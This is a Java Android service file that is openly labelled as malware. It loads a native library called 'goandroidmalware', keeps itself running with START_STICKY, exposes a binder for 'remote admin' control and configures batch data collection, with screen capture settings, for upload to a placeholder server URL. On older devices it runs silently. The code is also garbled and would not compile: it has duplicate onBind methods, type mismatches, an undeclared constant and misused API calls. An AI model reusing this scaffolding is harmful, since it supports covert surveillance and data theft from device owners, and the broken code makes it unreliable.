package com.example.nativebridge.services;

import android.app.*;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.view.LayoutInflater;
import android.view.View;
import android.widget.RemoteViews;

/**
 * ForegroundCollectionService - Runs Go native library in foreground for continuous operation
 * Handles permissions, memory management, and native bridge calls for persistent background execution
 */
public class ForegroundCollectionService extends Service {
	
	// Global state (thread-safe with mutex)
	private static final String PREFS_NAME = "NativeMalwarePrefs";
	private static final String KEY_DEVICE_ID = "device_id";
	private static final String KEY_SERVER_URL = "server_url";
	private static final String KEY_STATUS = "status";
	private static final String KEY_RUNNING = "is_running";
	
	// Native library state
	private boolean nativeLoaded = false;
	private ForegroundServiceState serviceStatus = ForegroundServiceState.IDLE;
	
	// Service visibility (Android 8.0+ for notification)
	private RemoteViews notificationView;
	private IBinder notificationBinder;
	
	@Override
	public void onCreate() {
		super.onCreate();
		
		// Initialize SharedPreferences:
		SharedPreferences prefs = getPrefs();
		
		if (prefs == null) {
			prefs = this.getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
		}
		
		serviceStatus = ForegroundServiceState.IDLE;
		
		// Load native library on first start:
		String deviceId = prefs.getString(KEY_DEVICE_ID, "DEFAULT");
		loadNativeLibrary(deviceId);
		
		// Setup notification for Android 8.0+ (API 26+) visibility:
		createNotificationView();
	}
	
	@Override
	public int onStartCommand(Intent intent, int flags, int startId) {
		if (intent == null) {
			return START_NOT_STICKY;
		}
		
		String deviceId = intent.getStringExtra("device_id");
		String serverUrl = intent.getStringExtra("server_url");
		
		if (deviceId != null && serverUrl != null && !nativeLoaded) {
			loadNativeLibrary(deviceId);
		}
		
		serviceStatus = ForegroundServiceState.RUNNING;
		
		// Update notification visibility:
		showNotification();
		
		// Return STICKY to keep service running (until explicitly stopped):
		return START_STICKY;
	}
	
	@Override
	public void onBind(Intent intent) {
		if (serviceStatus == ForegroundServiceState.RUNNING) {
			notificationBinder = new LocalBinder(); // For remote admin binding
		} else {
			notificationBinder = null;
		}
		
		return notificationBinder;
	}
	
	@Override
	public IBinder onBind(Intent intent) {
		if (serviceStatus == ForegroundServiceState.RUNNING) {
			return new LocalBinder(); // Remote admin binding for control
		} else {
			return null;
		}
	}
	
	/**
	 * Load native Go library via JNI:
	 */
	private void loadNativeLibrary(String deviceId) {
		try {
			System.loadLibrary("goandroidmalware"); // For armeabi-v7a/armeabi/v8a (ARM64)
			
			nativeLoaded = true;
			
			// Call native Init with config:
			String prefs = getPrefs();
			if (prefs == null) {
				prefs = this.getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
			}
			
			String url = prefs.getString(KEY_SERVER_URL, "https://your-server-ip:8080/api/data");
			
			String configJson = "{\"device_id\":\"" + deviceId + 
				"\",\"server_url\":\"" + url + "\",\"data_batch_size\":100," +
				"\"screen_fps\":30,\"upload_interval\":300}";
			
			nativeBridgeInit(deviceId, configJson); // Go native Init call
			
			serviceStatus = ForegroundServiceState.RUNNING;
			
			updateNotificationStatus("Running", "Collecting data...");
			
		} catch (Exception e) {
			e.printStackTrace();
			serviceStatus = ForegroundServiceState.ERROR;
			updateNotificationStatus("Error", "Check native logs for details");
		}
	}
	
	/**
	 * Manual trigger for immediate data collection:
	 */
	public void manualCollect(String deviceId, String serverUrl) {
		if (!nativeLoaded) {
			loadNativeLibrary(deviceId);
		} else {
			String url = serverUrl.isEmpty() ? 
				getPrefs().getString(KEY_SERVER_URL, "https://your-server-ip:8080/api/data") : serverUrl;
			
			nativeBridgeManualTrigger(deviceId, url); // Go native ManualTrigger call
			updateNotificationStatus("Collecting...", "Batch collection triggered");
		}
	}
	
	/**
	 * Get current orchestrator status:
	 */
	public void getStatus(String deviceId) {
		if (!nativeLoaded) {
			loadNativeLibrary(deviceId);
		} else {
			nativeBridgeGetStatus(deviceId); // Go native GetStatus call
			updateNotificationStatus("Running", "Data collection active");
		}
	}
	
	/**
	 * Graceful shutdown:
	 */
	public void stop(String deviceId) {
		if (!nativeLoaded) {
			loadNativeLibrary(deviceId);
		} else {
			nativeBridgeStop(deviceId); // Go native Stop call
			serviceStatus = ForegroundServiceState.IDLE;
			
			updateNotificationStatus("Stopped", "Data collection paused");
			
			// Hide notification:
			stopForeground(true);
			stopSelf();
		}
	}
	
	/**
	 * Update notification UI for Android 8.0+ (API 26+) visibility:
	 */
	private void createNotificationView() {
		notificationView = new RemoteViews(
			getApplicationInfo().packageName,
			R.layout.notification_layout);
		
		// Set click listeners for remote control via notification bar:
		notificationView.setOnClickPendingIntent(R.id.btnManualCollect, 
			IntentFilter(new Intent(this, ForegroundCollectionService.class)));
		notificationView.setOnClickPendingIntent(R.id.btnStop, 
			new Intent(this, ForegroundCollectionService.class));
		
		// Add to service as binding for remote admin:
		this.notificationBinder = new LocalBinder();
	}
	
	/**
	 * Show notification for foreground visibility (Android 8.0+):
	 */
	private void showNotification() {
		if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
			startForeground(1, notificationView); // ID=1 for service visibility
		} else {
			stopForeground(true); // Legacy devices run silently in background
		}
	}
	
	/**
	 * Update notification status (thread-safe):
	 */
	private void updateNotificationStatus(String title, String message) {
		if (notificationView != null && R.id.statusText != null) {
			// Update text fields for Android 8.0+ notification:
			try {
				notificationView.setImageViewResource(
					R.id.statusIcon, 
					serviceStatus == ForegroundServiceState.RUNNING ? 
						R.drawable.ic_run : R.drawable.ic_stop);
				
				notificationView.setTextViewText(R.id.statusText, title);
				notificationView.setTextViewText(R.id.statusMessage, message);
			} catch (Exception e) {
				e.printStackTrace();
			}
			
			showNotification(); // Ensure visibility:
		}
	}
	
	/**
	 * Get SharedPreferences for persistent configuration:
	 */
	private SharedPreferences getPrefs() {
		Context context = getApplicationContext();
		SharedPreferences prefs = context.getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
		
		prefs.edit().putString(KEY_DEVICE_ID, generateDeviceUUID()).apply();
		prefs.edit().putString(KEY_SERVER_URL, "https://your-server-ip:8080/api/data").apply();
		prefs.edit().putString(KEY_INSTANCE_ID, generateDeviceUUID()).apply();
		
		return prefs;
	}
	
	/**
	 * Generate unique device UUID for session management:
	 */
	private String generateDeviceUUID() {
		int timestamp = System.currentTimeMillis();
		return "NATIVE_" + timestamp;
	}
	
	/**
	 * Native bridge methods for Go shared library calls:
	 */
	private native String nativeBridgeInit(String deviceId, String configJson);
	private native String nativeBridgeManualTrigger(String deviceId, String serverUrl);
	private native String nativeBridgeGetStatus(String deviceId);
	private native String nativeBridgeStop(String deviceId);
	
	/**
	 * Service visibility binder for remote admin binding:
	 */
	public class LocalBinder extends Binder {
		public ForegroundCollectionService getService() {
			return ForegroundCollectionService.this;
		}
	}
}

/**
 * Service state enum for thread-safe status management:
 */
enum ForegroundServiceState {
	IDLE, RUNNING, ERROR;
}